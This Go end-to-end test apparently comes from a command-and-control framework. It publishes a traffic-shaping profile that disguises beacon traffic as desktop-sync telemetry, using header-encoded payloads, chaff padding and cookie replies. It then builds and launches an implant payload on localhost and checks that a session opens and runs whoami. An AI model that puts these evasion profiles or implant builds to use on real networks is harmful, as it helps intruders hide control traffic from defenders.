//go:build linux

package e2e

import (
	"database/sql"
	"os"
	"os/exec"
	"path/filepath"
	"testing"
	"time"
)

func m9BeaconHeaderProfileSpec() string {
	return `{
  "hosts": ["127.0.0.1"],
  "methods": ["POST", "GET"],
  "paths": ["/api/v2/telemetry", "/api/v2/events"],
  "route_mode": "random",
  "gate": {"token_in": "header", "token_header": "X-Request-Trace", "token_prefix": "tr-", "window_sec": 120, "skew_slices": 1},
  "upstream": {
    "placement": "header", "encoding": "base64url_nopad",
    "payload_field": "X-Client-Data", "timestamp_field": "X-Client-Ts", "chaff_field": "X-Client-Pad",
    "extra_fields": {"app": "desktop-sync"},
    "passthrough_headers": ["X-CS-Transport"]
  },
  "downstream": {
    "placement": "cookie", "status_code": 200, "encoding": "base64url_nopad",
    "payload_field": "sid"
  },
  "chaff": {"min_bytes": 8, "max_bytes": 24, "alphabet": "alnum_lower"}
}`
}

// TestM9BeaconShapingHeaderAndCookie verifies the Malleable/Shaping DSL v2
// header upstream placement, random multi-route selection and cookie
// downstream placement end to end against a real Teamserver and Rust payload.
func TestM9BeaconShapingHeaderAndCookie(t *testing.T) {
	if testing.Short() {
		t.Skip("M9 transport e2e skipped in -short")
	}
	e, firstSession := m9StartEnv(t, "m9-beacon-header", nil)
	dsn := "file:" + filepath.Join(e.dataDir, "teamserver.db") + "?mode=ro"
	db, err := sql.Open("sqlite", dsn)
	if err != nil {
		t.Fatal(err)
	}
	var listenerID string
	if err := db.QueryRow(`SELECT listener_id FROM listeners LIMIT 1`).Scan(&listenerID); err != nil {
		db.Close()
		t.Fatalf("read listener id: %v", err)
	}
	db.Close()
	profilePath := filepath.Join(e.dir, "beacon-header-profile.json")
	if err := os.WriteFile(profilePath, []byte(m9BeaconHeaderProfileSpec()), 0o600); err != nil {
		t.Fatal(err)
	}
	e.mustCtl("profile", "publish", "--listener", listenerID, "--id", "beacon-header", "--version", "1", "--file", profilePath)
	outPath := filepath.Join(e.dir, "payload-beacon-header")
	killDate := time.Now().UTC().Add(24 * time.Hour).Format(time.RFC3339)
	buildOut := e.mustCtl("build", "--listener", listenerID, "--out", outPath, "--source", e.root,
		"--server-url", "http://"+e.implantAddr, "--beacon-shaping", "--sleep", "1", "--jitter", "10", "--kill-date", killDate)
	parseBuildOutput(t, buildOut)
	logPath := filepath.Join(e.dir, "payload-beacon-header.log")
	payloadLog, err := os.OpenFile(logPath, os.O_CREATE|os.O_APPEND|os.O_WRONLY, 0o600)
	if err != nil {
		t.Fatal(err)
	}
	cmd := exec.Command(outPath)
	cmd.Stdout = payloadLog
	cmd.Stderr = payloadLog
	if err := cmd.Start(); err != nil {
		payloadLog.Close()
		t.Fatal(err)
	}
	t.Cleanup(func() { m3Kill(cmd); payloadLog.Close() })
	sessionID := e.waitForNewSession(firstSession)
	m9RunWhoami(t, e, sessionID)
}
